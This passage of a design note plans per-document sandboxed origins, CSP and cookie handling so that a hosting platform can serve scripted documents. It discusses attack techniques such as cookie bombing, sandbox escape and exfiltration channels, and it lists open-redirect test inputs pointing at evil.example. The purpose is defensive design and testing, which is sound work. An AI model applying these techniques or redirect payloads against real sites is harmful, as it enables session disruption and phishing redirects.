# Separate content domain (+ per-document origins & scripted documents) — design note

**Status:** **deferred — post-V1 (refreshed 2026-12 for pickup, Round 5: Kyle's decisions).**
Not built yet; this is the plan of record for when it ships. The motivating
feature is **scripted (JS) documents**, and **per-document origins on a separate
registrable content domain (`<docid>.slopcafe.tech`)** are the security and
storage architecture for them (§1). Within the Interoperable Context initiative,
scripted documents close the gap against the labs' native artifact and site
features — including stateful interactive tools (such as a game damage
calculator) that persist small user state in `localStorage` or `IndexedDB` and
recover it on the next visit.

The whole matter — domain split with per-document origins *and* JS support —
ships as one coherent capability: the split buys nothing a user notices until
scripts turn on, though it lands incrementally behind the `CONTENT_ORIGIN` /
`ALLOW_DOCUMENT_SCRIPTS` config ladder (§5). Three constraints are **locked**
and shape the whole design:

1. **Single-domain must stay a supported deployment.** A deployer who wants one
   origin changes nothing; multi-origin content serving is opt-in and is
   *required only* for JS (§5). Static-only single-domain is the safe default and
   stays byte-identical to today.
2. **Scripted documents must NOT be forced-public.** Private docs are scriptable
   from day one of this feature. This is the constraint that pulls the
   **content-origin capability token** (§6) into the core design rather than a
   follow-up — without it, the cookie boundary would make "private + scripted"
   impossible and JS would be a public-only tier, which we explicitly reject.
   *(Whether to stage private-only vs. both on day one is noted under open
   decisions below.)*
3. **Every document's content is served from its own stable origin,
   `<docid>.slopcafe.tech`.** Per-document origins are the **plan of record**,
   not an optional follow-up. Giving each document its own unguessable subdomain
   on a separate registrable domain is what makes `sandbox="allow-scripts
   allow-same-origin"` safe — unlocking per-document `localStorage` and
   `IndexedDB` for stateful scripted tools while isolating every document from
   `slopcafe.com` and from every other document (§1, §4, §9–§10).

This note follows the shape of [`vector-search-design.md`](vector-search-design.md):
problem → decisions → mechanics → storage & cookies → DNS/TLS → threat model →
deferred. It builds on the three-plane reframing in **GitHub issue #26**, adopts
the per-document origin architecture of
[`agent-knowledge-host-spec-PLATFORM-v2.md`](agent-knowledge-host-spec-PLATFORM-v2.md)
§7.1 (cross-referenced in §16), and supersedes the earlier flat-domain
assumption in [`agent-knowledge-host-spec-SOLO-v1.md`](agent-knowledge-host-spec-SOLO-v1.md)
§0/§5/§7 when built.

Throughout, the worked example uses `slopcafe.com` as the **app origin** and
`*.slopcafe.tech` as the **per-document content origins**, where `<docid>` is
the deterministic, DNS-safe keyed one-way HMAC label of the document's
unguessable 128-bit `public_id` (§4).

---

## Status 2026-12

Audited against `main` (`99b87e2`, 21 migrations, sanitizer `ammonia-v1.8`) as
Kyle picks this back up with the newly registered `slopcafe.tech` content domain
and adopts **per-document origins (`<docid>.slopcafe.tech`)** as the plan of
record (QL-871).

### Key architectural decisions in this refresh

- **Per-document origins (`<docid>.slopcafe.tech`) with keyed one-way HMAC
  labels (decided):**
  Because Slopcafe's existing `public_id` (`PUBLIC_ID_RE = /^[A-Za-z0-9_-]{22}$/`)
  is case-sensitive URL-safe base64 containing uppercase letters, `_` (illegal
  in DNS/TLS hostnames), and possible leading/trailing `-`, the subdomain label
  `<docid>` is a **keyed one-way HMAC label**:
  `docOriginLabel(public_id, ORIGIN_LABEL_KEY) = base32Lower(HMAC-SHA256(ORIGIN_LABEL_KEY, public_id).slice(0, 16))`
  (128 bits → strictly 26 lowercase RFC 4648 base32 characters `/^[a-z2-7]{26}$/`,
  §4.1). It requires zero D1 schema migration, is 100% RFC 1123 & wildcard TLS
  valid, prevents `public_id` from leaking in DNS resolver logs or cleartext
  TLS SNI, and binds strictly to the route's `:id` before touching D1.
  `ORIGIN_LABEL_KEY` is a dedicated permanent secret (distinct from
  `HMAC_PEPPER`/`OPERATOR_TOKEN`) that **must never rotate**.
- **One Worker, app Custom Domain + wildcard & apex Workers Routes + HSTS
  preload (decided):** Origin isolation comes from the browser hostname
  (`<docid>.slopcafe.tech` ≠ `slopcafe.com`, and `<docA>.slopcafe.tech` ≠
  `<docB>.slopcafe.tech`), sharing D1 (`META`) and R2 (`DOCS`). Because
  Cloudflare **Workers Custom Domains do not support wildcards**, `slopcafe.com`
  stays `custom_domain = true` while `*.slopcafe.tech/*` uses a **Workers
  Route** backed by a proxied wildcard DNS record (`AAAA * → 100::`, Proxied —
  supported on all plans including Free) and covered automatically by
  Cloudflare's free **Universal SSL** first-level wildcard certificate (§4, §12).
  Because HSTS `includeSubDomains` on one doc origin does not protect sibling
  `<docid>.slopcafe.tech` hosts, the bare apex `slopcafe.tech` is also proxied
  (`AAAA @ → 100::`, Workers Route `slopcafe.tech/*`, returning opaque `404` or
  HTTPS `302` → `https://slopcafe.com`), with Always Use HTTPS (same-host
  `http://slopcafe.tech` → `https://slopcafe.tech` first), zone HSTS
  `max-age=31536000; includeSubDomains; preload`, and submission to
  **`hstspreload.org`** (§12). A zone WAF Custom Rule and Rate Limit on
  `slopcafe.tech` are **PR 2 rollout requirements** so random wildcard traffic
  cannot exhaust the shared Worker request budget (§12).
- **Framed-only viewer for ALL documents — no standalone mode (decided):**
  **Every** document (static and scripted, public and private, live and
  historical) opens **only** inside the `slopcafe.com` viewer. The content
  origin serves document bytes **only** as an iframe of `slopcafe.com`
  (`Sec-Fetch-Dest: iframe` paired with `frame-ancestors https://slopcafe.com`).
  A top-level browser visit (`Sec-Fetch-Dest: document`) to `/d/:id/raw` or
  `/d/:id/v/:n/raw` syntactically `302`-redirects to `https://slopcafe.com/d/:id`
  (or `/d/:id/v/:n`) with any `?t=` query stripped and before D1; anything else
  (absent or other `Sec-Fetch-Dest`) fails closed with opaque `404`. **"Open
  standalone" is removed entirely** — it was never an intended use case. API
  and MCP reads (`read_document`, Bearer REST on `slopcafe.com`) are unaffected.
  This closes top-level self-navigation across all documents (every rendered
  frame runs under `SHELL_CSP`'s exact `frame-src https://<docid>.slopcafe.tech`),
  eliminates the private/public framing split, and unifies browser storage into
  one partition (§4.2, §8, §10, §14). HTTP CSP `sandbox` stays on `/raw` as
  defense in depth against shell/header drift and non-standard clients (§8).
- **Scripted sandbox gains `allow-same-origin` (still no popups in v1):**
  Scripted versions render with `sandbox="allow-scripts allow-same-origin"` in
  **both** the iframe attribute and the defense-in-depth HTTP response CSP
  `sandbox` directive, paired with explicit `worker-src 'none'; child-src
  'none'; frame-src 'none'; object-src 'none'; manifest-src 'none'` (never
  relying on `default-src` fallback when `script-src` is set) and hardening
  headers (`Permissions-Policy` deny-all, `Origin-Agent-Cluster: ?1`,
  `Cross-Origin-Resource-Policy: same-origin`, `X-DNS-Prefetch-Control: off`)
  (§8–§9). Combining `allow-scripts` + `allow-same-origin` is safe here
  **only** because `<docid>.slopcafe.tech` is cross-site from the `slopcafe.com`
  embedder (preventing `window.frameElement` / `window.parent` sandbox escape),
  unique to that single document, and holds zero app credentials. Popups remain
  off in v1, and `SHELL_CSP`'s exact `frame-src https://<docid>.slopcafe.tech`
  is the **load-bearing control** that prevents framed self-navigation
  exfiltration (§8, §14).
- **Per-document storage (`localStorage` / `IndexedDB`) with single-partition
  & Safari caveats:** Storage is per origin (`<docid>.slopcafe.tech`), persists
  across versions of the same document, and — because every document opens only
  inside the `slopcafe.com` viewer — lives in a single consistent partition
  `(https://slopcafe.com, https://<docid>.slopcafe.tech)` with no
  framed-vs-standalone bucket split. Chrome and Firefox persist framed storage
  across restarts (permanently tied to `APP_ORIGIN`'s site and permanent
  `ORIGIN_LABEL_KEY`, requiring `try/catch` around storage access for
  third-party-cookie-blocked Chrome profiles); Safari treats third-party iframe
  storage as ephemeral across Safari quits, so durable scripted tools should
  include copy/paste JSON export/import. Draft previews at `/d/:id/v/:n` omit
  `allow-same-origin` by default so drafts cannot corrupt live state, backed by
  a per-origin `Clear-Site-Data: "storage"` reset lever (§10).
- **Cookie-free content domain & cookie bombing (`Domain=slopcafe.tech`)
  accepted residual (decided):** The platform never sets or reads cookies on
  `slopcafe.tech` (never attach Cloudflare Access). Because the Public Suffix
  List (PSL) is not a realistic fix for SOLO (≥2-year registration + PSL
  declines small projects not serving thousands of users) and Cloudflare
  enforces its 128 KB edge request header limit *before* Transform Rules and
  Workers run, domain-wide cookie bombing by an `allow-same-origin` script is
  an **accepted, documented residual risk**, mitigated with automatic
  opportunistic `Clear-Site-Data: "cookies"` on sub-128 KB `Cookie`-bearing
  requests, manual `slopcafe.tech` cookie clearing as the guaranteed recovery
  fallback (`slopcafe.com` login stays intact), a staging cookie-bomb test, and
  an optional prelude freezing `Document.prototype.cookie` and
  `window.cookieStore` strictly as **defense in depth** (bypassable via
  `about:blank` iframes) (§11.1, §14). *(Operator-only scripted opt-in is left
  unchanged under open decisions below; Kyle is still discussing that point and
  a later round will revisit it.)*

### Codebase audit findings (Rounds 1–2 & Round 5)

- **Worker wrapper stack (`src/index.ts`):**
  `withAudit(wrapWithOAuth(withCors(withHeadSupport(innerHandler))))`.
  `withContentOrigin` must sit **outside `wrapWithOAuth` and `withCors`**
  (sharing `withHeadSupport` on the content branch) so `*.slopcafe.tech` never
  serves `/mcp`, `/token`, `/register`, `/.well-known/oauth-*`, or CORS
  preflights — and in multi-origin mode must exact-match `APP_ORIGIN` host,
  strictly match `<docid>.slopcafe.tech` (single canonical 26-char lowercase
  base32 HMAC label), serve bare `slopcafe.tech` apex with `404` or HTTPS `302`
  → `https://slopcafe.com` (never docs or APIs; carries HSTS preload headers),
  and return opaque `404` for everything else, including multi-level subdomains,
  `*.workers.dev`, and preview URLs (§4, §12).
- **Module layout (#72):** `src/serve.ts` split into `src/serve-policy.ts`,
  `src/serve-shell.ts`, `src/serve.ts`, and `src/serve-retired-slug.ts`, plus
  `src/served-version.ts` (#43); `wrangler.toml` is gitignored
  (`wrangler.toml.example` is tracked and ships `workers_dev = true`); MCP split
  into `src/mcp.ts`, `src/mcp-apps.ts`, `src/mcp-toolset.ts`,
  `src/mcp-tools/*.ts`, and `src/mcp-app-template.html` (§13).
- **Per-version script profile:** because `H` is sanitized at write time per
  version (`src/document-write.ts`), `published_ver` and `current_ver` can
  differ, and both `POST /admin/restore` (`src/backup.ts`) and the identical-write
  no-op collapse key on the write-time sanitize step, the script profile belongs
  on `versions` (like `source_format`), not `documents`, with its own
  `sanitizer_v` stamp and included in the no-op collapse key (§9, §11).
- **Routes, #43 pinning & relative links:** four shells embed `/raw` (`/` via
  `HOMEPAGE_PUBLIC_ID`, `/d/:id`, `/s/:slug`, `/d/:id/v/:n`), while bundled
  `/docs/*` (`src/platform-docs.ts`) stays static on `slopcafe.com`; public
  `/raw` serves `published_ver` (`SERVED_VER_SQL`); `/d/:id/v/:n/raw` is
  operator-only for *both* public and private docs (so tokens need `"live" |
  "version"` scope); and sanitizer v1.6/v1.7 relative `/d/`, `/s/`, `/docs/`
  links require syntactic `302` redirects on `<docid>.slopcafe.tech` →
  `APP_ORIGIN` for `/s/*`, `/docs` / `/docs/*`, and any `/d/*` path not ending
  in `/raw` (§4, §6–§7).
- **Homepage (`/` / `HOMEPAGE_PUBLIC_ID`) & project docs (`/docs/*`,
  `src/seed-docs.ts`) compatibility audit under framed-only `/raw` (Round 5):**
  Audited `src/serve-shell.ts`, `src/index.ts`, `src/platform-docs.ts`,
  `src/seed-docs.ts`, `scripts/platform-docs.json`, and `test/e2e/` — **neither
  the homepage nor project documentation depends on standalone or top-level
  `/raw` serving** (§4.3):
  - `GET /` (`serveHomepage`, `HOMEPAGE_PUBLIC_ID` in `src/serve-shell.ts`)
    already renders a toolbar-less HTML shell on `slopcafe.com` with an
    `<iframe sandbox src="/d/${homepageId}/raw">` (never inline at top level).
    PR 2 wires `serveHomepage` alongside `/d/:id`, `/s/:slug`, and `/d/:id/v/:n`
    to frame `https://<homepageDocId>.slopcafe.tech/d/${homepageId}/raw` with
    exact `frame-src`, which sends `Sec-Fetch-Dest: iframe` and satisfies
    `frame-ancestors https://slopcafe.com` with zero breakage and unchanged `/`
    SEO (`<title>`/OG tags on the shell, no `noindex`). *(If `serveHomepage`
    were omitted when app-origin `/raw` becomes Bearer-only, `/` would show a
    404 iframe — explicitly covered and tested in PR 2.)*
  - Bundled platform documentation (`/docs`, `/docs/:name`, `/docs/:name/raw`
    in `src/platform-docs.ts`) retired the old "docs mirrored as Slopcafe
    documents" workflow in GitHub issue #4; all 22 docs in
    `scripts/platform-docs.json` compile into `src/generated/` at build time and
    stay static on `slopcafe.com` (`/docs/:name` framing same-origin
    `/docs/:name/raw`), completely unaffected by `<docid>.slopcafe.tech`.
  - The two corpus-seeded docs (`src/seed-docs.ts`:
    `slopcafe-docs-http-api-quickstart`, `slopcafe-docs-publishing-guide`) exist
    for MCP/agent reads (`read_document`, `search_documents`, `load_context_pack`,
    Bearer REST on `slopcafe.com`), and humans opening `/s/slopcafe-docs-…` load
    the normal `slopcafe.com` viewer shell — unaffected. Any legacy pre-issue-#4
    corpus docs render through the same viewer shells and syntactic link
    redirects.
  - **What *would* break:** only uncredentialed, non-iframe `curl`/HTTP scripts
    fetching `/d/:id/raw` directly in multi-origin mode (such as
    `test/e2e/published-version.sh` lines 83/89/118 or the anonymous
    `curl -I /d/:id/raw` example in `docs/http-api.md`). Single-domain mode
    stays byte-identical so existing single-domain E2E tests do not break; in
    multi-origin mode, programmatic callers use Bearer REST or MCP on
    `slopcafe.com`, direct browser hits to `<docid>.slopcafe.tech/d/:id/raw`
    redirect `302` to `https://slopcafe.com/d/:id`, and PR 5 updates
    `docs/http-api.md` + E2E coverage (§4.3).
- **Bearer/CORS, all consumers of `H`, MCP Apps, mobile app, backup & search:**
  app-origin Bearer API reads (including `CORS_ALLOWED_ORIGINS` web clients)
  stay on `slopcafe.com` while blocking uncredentialed/cookie browser `/raw`
  renders — and add bare CSP `sandbox` (opaque, zero flags) plus
  `X-Script-Profile` on app-origin `/raw`, `/d/:id`, and `/s/:slug` byte
  responses (§3, §11.2); **every** envelope that returns rendered `H` (`read_document`
  `format:"html"`, `view_document`, HTTP byte/metadata responses) must carry
  `script_profile`; MCP Apps (`docs/design/mcp-apps-design.md`, `view_document`)
  relies on script-free `H` for its shadow-root fallback (`on*=` handlers
  execute via `innerHTML`) and needs its guardrail in PR 3 before any door can
  write scripted versions (§11.3); the **Flutter mobile app** (which claims
  `/d/*` and `/s/*` via App Links / Universal Links in `src/app-links.ts` and
  fetches `H` over Bearer `/s/:slug` & `/d/:id`) must have its HTML renderer
  audited before PR 4 (§11.2); `markdown.rs` already strips `<script>` subtrees;
  `src/backup.ts` (#9), `src/advisories.ts`, and `src/audit.ts` (#62) need
  per-version script profile support (§11.2, §13).

### Decided (plan of record) vs. open decisions for Kyle

**Decided (plan of record):**

- **Per-document origins (`<docid>.slopcafe.tech`)** are the plan of record,
  with `sandbox="allow-scripts allow-same-origin"` (in both iframe attribute and
  defense-in-depth HTTP CSP `sandbox`, no popups in v1) so scripted tools get
  per-document `localStorage` and `IndexedDB`.
- **Cookies & cookie bombing (`Domain=slopcafe.tech`) — Round 5 (formerly
  open decision #1):** The platform never sets or reads cookies on the content
  domain (no `Set-Cookie`, never Cloudflare Access). Domain-wide cookie bombing
  (>128 KB edge request header limit; PSL is not a realistic fix for SOLO) is an
  **accepted, documented residual risk**, paired with automatic opportunistic
  `Clear-Site-Data: "cookies"` whenever `contentHandler` sees a non-empty
  `Cookie` header (auto-healing sub-128 KB leaks without touching
  `localStorage`/`IndexedDB`), manual `slopcafe.tech` cookie clearing as the
  guaranteed recovery fallback (`slopcafe.com` login stays intact), a staging
  cookie-bomb test, and an optional prelude freezing `Document.prototype.cookie`
  and `window.cookieStore` strictly as **defense in depth** (accident
  prevention only — bypassable via `about:blank` iframes) (§11.1, §14).
  *(Operator-only scripted opt-in is left unchanged under open decisions below;
  Kyle is still discussing that point and a later round will revisit it.)*
- **Framed-only viewer for ALL documents — no standalone mode — Round 5
  (formerly open decision #2):** **ALL** documents (static and scripted, public
  and private, live and historical) open **only** inside the `slopcafe.com`
  viewer. `<docid>.slopcafe.tech` serves document bytes only as an iframe of
  `slopcafe.com` (`Sec-Fetch-Dest: iframe` plus `frame-ancestors
  https://slopcafe.com`). A top-level browser visit (`Sec-Fetch-Dest: document`)
  to `/d/:id/raw` or `/d/:id/v/:n/raw` syntactically `302`-redirects to
  `https://slopcafe.com/d/:id` (or `/d/:id/v/:n`) with query strings (`?t=`)
  stripped and before D1; anything else fails closed with opaque `404`. **"Open
  standalone" is removed entirely.** API and MCP reads (`read_document`, Bearer
  REST) come from `slopcafe.com` and are unaffected (§4.2, §4.3, §8, §10, §14).
- **Keyed one-way HMAC `<docid>` subdomain label — Round 5 (formerly open
  decision #3):** Adopt `docOriginLabel(public_id, ORIGIN_LABEL_KEY) =
  base32Lower(HMAC-SHA256(ORIGIN_LABEL_KEY, public_id).slice(0, 16))` (128 bits
  → 26 lowercase base32 chars `/^[a-z2-7]{26}$/`), verified forward against
  `:id` before touching D1. `ORIGIN_LABEL_KEY` is a dedicated permanent secret
  (distinct from `HMAC_PEPPER`/`OPERATOR_TOKEN`) that **must never rotate**
  (§4.1, §5).
- **Proxied bare `slopcafe.tech` apex + HSTS preload — Round 5 (formerly open
  decision #4):** Provision a proxied apex `AAAA @ → 100::` with Worker route
  `slopcafe.tech/*` returning opaque `404` or HTTPS `302` →
  `https://slopcafe.com`, Always Use HTTPS (`http://slopcafe.tech` →
  `https://slopcafe.tech` same-host first), zone HSTS `max-age=31536000;
  includeSubDomains; preload`, and submission to **`hstspreload.org`** (§12).

**Remaining open decisions before implementation begins:**

1. **JS & interactive HTML scope:** inline `<script>` only (`script-src
   'unsafe-inline'`, never `'self'`, paired with explicit `worker-src 'none'`)
   vs `<script type="module">` / CDN imports / `wasm-unsafe-eval`? Admit
   `<button>`, `<input>`, `<select>`, `<textarea>`, `<canvas>`, `<dialog>`
   alongside `<script>`? **Recommendation:** keep `on*=` attributes stripped
   (require `<script>` + `addEventListener`), which also defends
   `#doc-fallback`'s `innerHTML` path (§11.3). Client-side calculators using
   `<input>`/`<button>` + `addEventListener` do **not** need `allow-forms` (§9).
2. **Network, popup & dead-link policy on scripted docs:** keep
   `connect-src 'none'` (blocks `fetch`/XHR/`WebSocket`/`EventSource`/
   `sendBeacon`, plus `webrtc 'block'` where supported, `X-DNS-Prefetch-Control:
   off`, and `'self'` dropped from `img-src`/`font-src` on scripted versions —
   not "zero exfiltration"; see residual channels in §14) vs host allowlist vs
   `connect-src https:`? **Locked for v1 popups:** scripted frames omit
   `allow-popups` and `allow-popups-to-escape-sandbox`, paired with a visible
   "Scripted document" marker in the shell chrome and
   `Cross-Origin-Opener-Policy: same-origin` on app-origin HTML (§8–§9).
   **Consequence requiring explicit acceptance:** because scripted frames have
   no `allow-popups` *and* `SHELL_CSP`'s exact `frame-src
   https://<docid>.slopcafe.tech` blocks in-frame navigation to any other
   origin (including `/s/*` redirects to `slopcafe.com`), **scripted documents
   have no working clickable links at all in v1** (neither outbound nor
   cross-document). **Recommendation:** accept dead clickable links in v1
   scripted tools (self-contained widgets/calculators; display copyable URLs if
   needed) rather than weakening popup or `frame-src` boundaries.
3. **Public vs. private rollout & opt-in authority (under discussion for a later
   round):** enable scripted docs for both private and public documents from day
   one (locked constraint #2) or stage private-only first? **Current standing
   requirement while `slopcafe.tech` is off the PSL:** scripted opt-in **must
   remain operator-only** (like `visibility`/`promote`) — do not relax to
   agent-declarable while cookie bombing stands. *(Left unchanged from Round 4;
   Kyle is still discussing this point and a later round will revisit it.)*
4. **Per-version vs. per-document script profile & draft preview isolation:**
   **Recommendation:** store the script profile **per version** on `versions`
   (like `source_format`), derive sandbox/CSP from the served version's profile,
   include it in the identical-write collapse key, treat changing it as a
   content write (§9), and render `/d/:id/v/:n` **without `allow-same-origin`
   by default** so unpromoted drafts cannot corrupt the operator's live saved
   state (§10.1).
5. **Static documents at rung 2:** **Recommendation:** move **all**
   browser-framed `/raw` bytes (static + scripted) to `<docid>.slopcafe.tech` at
   rung 2 (keeping static versions opaque-origin and scriptless — uniform
   framed-only path, seamless static↔scripted promotion, app-origin `/raw`
   becomes Bearer-only; de-risk PR 2 by shipping with `CONTENT_ORIGIN` unset
   first), accepting the decided cookie-bombing residual that a `*.slopcafe.tech`
   cookie bomb would also disrupt static docs until cleared.
6. **JS-generated content in `/text`, search, Vectorize & packs:** scripted
   versions whose visible body is constructed by JS will yield empty/sparse
   text from `htmlToMarkdown` (`/text`, FTS5, Vectorize embeddings, context
   packs). Accept that (with authoring guidance to include static semantic
   markup / title / description), or require a non-empty static fallback body?
7. **MCP Apps (`view_document`) handling:** degrade scripted versions to a
   metadata card ("Open on the web") or serve a static-sanitized fallback
   preview (never injecting script-bearing HTML into `#doc-fallback`)?
8. **Relative on-platform links on `<docid>.slopcafe.tech`:** confirm syntactic
   `302` redirects for `/s/*`, `/docs` / `/docs/*`, and any `/d/*` path not
   ending in `/raw` → `APP_ORIGIN` (recommended for static docs'
   `target="_blank"` links; keeps R2 bytes origin-agnostic while preserving
   `/d/<id>/v/<n>`, `/manage`, and `/text` links).

*(Note: Cloudflare WAF host/path/method filtering and rate-limiting on the
`slopcafe.tech` zone are a **required PR 2 rollout gate** in §12 to protect the
shared Worker request budget.)*

### Proposed implementation plan (PR-sized slices)

1. **PR 1 — Config readers, keyed HMAC DNS-label helper & pure capability-token
   core**
   (`src/content-origin.ts`, `src/content-cap.ts`, `src/env.ts`,
   `wrangler.toml.example`): fail-safe config ladder helpers (requiring
   dedicated permanent secret `ORIGIN_LABEL_KEY` alongside distinct `APP_ORIGIN`
   whenever `CONTENT_ORIGIN` is set; fail closed if unset or empty);
   deterministic keyed one-way DNS-safe origin label
   `docOriginLabel(publicId, labelKey)` (`base32Lower(HMAC-SHA256(labelKey,
   publicId).slice(0, 16))` → strictly `/^[a-z2-7]{26}$/`),
   `docOrigin(env, publicId)`, `parseContentHost(host, env)`
   (**lowercase-then-match**, matching `new URL()` host normalization,
   distinguishing strict `<26-char-label>.<content-host>` vs. bare apex
   `<content-host>`, and rejecting trailing dots, multi-level subdomains, wrong
   ports, and invalid labels); and pure scoped `mintContentCap` /
   `verifyContentCap` (`pv: 1`, `s: "live" | "version"`, `HMAC_PEPPER` +
   `CAP_EPOCH`, fail-closed if pepper unset; verifying signature hex shape
   `/^[0-9a-f]{64}$/` length-check **before** `timingSafeEqual`, exact string
   `d` matching `PUBLIC_ID_RE`, and `v` as a safe integer `>= 1`).
   *Tests:* `test/content-cap.test.mjs` and `test/content-origin.test.mjs`
   (HMAC label determinism, 26-char `[a-z2-7]` shape, distinct outputs across
   distinct `public_id`s and distinct `ORIGIN_LABEL_KEY`s across the entire
   `PUBLIC_ID_RE` alphabet including uppercase, `_`, leading/trailing `-`;
   fail-closed when `ORIGIN_LABEL_KEY` is missing/empty with `CONTENT_ORIGIN`
   set; `parseContentHost` lowercases hostnames before matching strict
   `<26-char-label>.<content-host>`, identifies bare `slopcafe.tech` apex
   distinctly, and rejects multi-level `a.b.slopcafe.tech`, `www.slopcafe.tech`,
   wrong-length labels, trailing-dot hosts, wrong ports, and unknown hosts;
   token round-trip, expiry, tamper, oversized/non-hex sig rejected before
   compare, non-integer/`< 1` `v` rejected, non-string/mismatched `d` rejected,
   scope/doc/version mismatch, epoch/pepper rotation, empty pepper, config
   ladder).
2. **PR 2 — Outermost host dispatch, framed-only gate, token wiring,
   per-document static serving & zone WAF/HSTS rollout gate**
   (`src/index.ts`, `src/serve-policy.ts`, `src/serve-shell.ts`, `src/serve.ts`,
   wiring `src/content-origin.ts` + `src/content-cap.ts`):
   `withContentOrigin` outside `wrapWithOAuth` + `withCors` (with
   `withHeadSupport`), exact-matching `APP_ORIGIN` host, strictly matching
   `<26-char-label>.slopcafe.tech` for `contentHandler`, answering bare
   `slopcafe.tech` apex with opaque `404` or HTTPS `302` → `https://slopcafe.com`
   (never docs/APIs; for HSTS preload), and returning opaque `404` for every
   other host (including multi-level subdomains, `*.workers.dev`, and preview
   URLs); mandatory host-to-path binding
   (`timingSafeEqual(hostLabel, docOriginLabel(pathId, labelKey))`) and
   `Service-Worker` header rejection (`404`) checked **before D1** on
   `/d/:id/raw` and `/d/:id/v/:n/raw`; **uniform framed-only gate on ALL
   documents** checked **before D1** (`Sec-Fetch-Dest === "iframe"` → proceed
   to D1/token/R2 and serve bytes with `frame-ancestors https://slopcafe.com`;
   `Sec-Fetch-Dest === "document"` → syntactic `302` redirect to
   `${APP_ORIGIN}/d/${id}` or `${APP_ORIGIN}/d/${id}/v/${n}` **stripping any
   query string (`?t=`)** with `Referrer-Policy: no-referrer` and
   `Cache-Control: no-store`; absent or any other `Sec-Fetch-Dest` → fail closed
   with opaque `404`); opportunistic `Clear-Site-Data: "cookies"` whenever
   `contentHandler` sees a non-empty `Cookie` header; wiring `mintContentCap`
   into all private/historical app-origin shells (`src/serve-shell.ts`,
   `src/serve.ts`) and `verifyContentCap` into `contentHandler`; static
   content-origin `/raw` responses emitting explicit `worker-src 'none';
   child-src 'none'; frame-src 'none'; object-src 'none'; manifest-src 'none'`,
   defense-in-depth HTTP CSP `sandbox allow-popups
   allow-popups-to-escape-sandbox` (opaque origin, scriptless),
   `Permissions-Policy` deny-all, `Origin-Agent-Cluster: ?1`,
   `Cross-Origin-Resource-Policy: same-origin`, and `X-DNS-Prefetch-Control:
   off`, never emitting a JavaScript MIME type on content hosts; syntactic
   `302` link redirects (`/s/*`, `/docs`, `/docs/*`, and `/d/*` not ending in
   `/raw`, origin-validated); all four shells (`/` via `HOMEPAGE_PUBLIC_ID`,
   `/d/:id`, `/s/:slug`, `/d/:id/v/:n`) wired to
   `https://<docid>.slopcafe.tech/d/:id/raw` (or `/v/:n/raw`) with exact per-doc
   `frame-src https://<docid>.slopcafe.tech` in `SHELL_CSP`; app-origin `/raw`
   restricted to Bearer-only in multi-origin mode **with bare CSP `sandbox`**
   (opaque, zero flags) added to app-origin Bearer `/raw`, `/d/:id`, and
   `/s/:slug` byte responses; `/healthz` status block; wildcard + apex route
   commented examples in `wrangler.toml.example`.
   *Rollout & zone gate (required before enabling `CONTENT_ORIGIN` in prod):*
   PR 2 is the highest-risk slice (it re-routes all traffic and makes app-origin
   `/raw` Bearer-only in multi-origin mode). **Ship PR 2 with `CONTENT_ORIGIN`
   unset in production first** to prove zero regression in single-domain
   pass-through mode, then enable `CONTENT_ORIGIN` on staging and verify the
   full §12 new-zone checklist on `slopcafe.tech`: proxied wildcard DNS
   (`AAAA * → 100::`) + Workers Route (`*.slopcafe.tech/*`), proxied apex DNS
   (`AAAA @ → 100::`) + Workers Route (`slopcafe.tech/*`), **WAF Custom Rule on
   host shape (`len(http.host) eq 40` or apex)/method/path + Rate Limiting
   rule** protecting the shared Worker budget, Universal SSL, Always Use HTTPS
   (same-host `http://slopcafe.tech` → `https://slopcafe.tech` first) + zone
   HSTS (`max-age=31536000; includeSubDomains; preload`) + **`hstspreload.org`
   submission**, and Scrape Shield / Email Address Obfuscation / Rocket Loader /
   Web Analytics RUM / Bot Fight Mode all explicitly disabled (never Cloudflare
   Access).
   *Tests:* unit tests for per-doc CSP builders (exact `frame-src`,
   `frame-ancestors`, explicit `worker-src`/`child-src`/`frame-src`/
   `object-src`/`manifest-src 'none'`, defense-in-depth HTTP CSP `sandbox`, bare
   `sandbox` on app-origin Bearer `/raw`, new hardening headers), host dispatch
   isolation (content host never emits `Set-Cookie`, ignores
   `Cookie`/`Authorization`, emits `Clear-Site-Data: "cookies"` when `Cookie` is
   present, returns `404` on `Service-Worker` header; cross-document host/path
   mismatch `<docA>.slopcafe.tech/d/<docB>/raw` → opaque `404` before D1 for
   both `iframe` and `document` requests; bare `slopcafe.tech` returns `404` or
   `302` → `https://slopcafe.com` and never serves docs/APIs;
   `www.slopcafe.tech`, `a.b.slopcafe.tech`, `*.workers.dev`, and preview URLs
   all `404`; `/mcp`, `/register`, `/token`, `/authorize`, `/login`, `/admin/*`,
   `/openapi.json`, `/healthz`, `/.well-known/*`, and `OPTIONS` all `404` on
   content hosts; `Host` uppercase normalization, default/custom port, and
   trailing-dot rejection), framed-only gate (`Sec-Fetch-Dest: iframe` serves
   bytes; `Sec-Fetch-Dest: document` on `/d/:id/raw` — including with `?t=…` —
   and `/d/:id/v/:n/raw` returns syntactic `302` to `APP_ORIGIN/d/:id` /
   `/d/:id/v/:n` **with `?t=` stripped** and no existence oracle; absent or
   other `Sec-Fetch-Dest` values — `empty`, `object`, `embed`, `frame`, `image`,
   `script`, `worker` — return opaque `404`), and redirect safety (targets cannot
   leave `APP_ORIGIN`: `/s//evil.example`, `/d//evil.example`, backslashes;
   `/d/<id>/v/<n>`, `/manage`, `/text` redirect while `/d/*/raw` does not);
   `test/e2e/content-domain.sh` (single-domain byte-identity, public/private/
   historical framed renders on `<docid>.slopcafe.tech` with
   `Sec-Fetch-Dest: iframe` and minted/verified `?t=`, top-level
   `Sec-Fetch-Dest: document` `302` → viewer stripping `?t=`, missing
   `Sec-Fetch-Dest` → `404`, cross-doc host/path mismatch `404`, `#43`
   `published_ver` pinning, instant revoke kill, opaque `404` parity,
   `If-None-Match` `304` after gate, browser test verifying `/` via
   `HOMEPAGE_PUBLIC_ID`, `/d/:id`, `/s/:slug`, `/d/:id/v/:n` all render framed
   while `/docs/:name` stays on `slopcafe.com`, and third-party framing from
   another origin is blocked by `frame-ancestors`).
3. **PR 3 — Schema, scripted sanitizer profile, all-consumer `H` guardrails,
   advisories & backup/restore**
   (`migrations/0022_…sql`, `sanitizer/src/lib.rs`, `src/sanitizer.ts`,
   `src/advisories.ts`, `src/document-write.ts`, `src/document-read.ts`,
   `src/serve.ts`, `src/backup.ts`, `src/contract.ts`, `src/audit.ts`,
   `src/mcp-tools/read-document.ts`, `src/mcp-tools/view-document.ts`,
   `src/mcp-app-template.html`, `openapi.json`): per-version script profile on
   `versions` (`versions.script_profile`, CHECK-pinned `'static' | 'scripted'`,
   default `'static'`), separate `sanitize_scripted` profile with its **own**
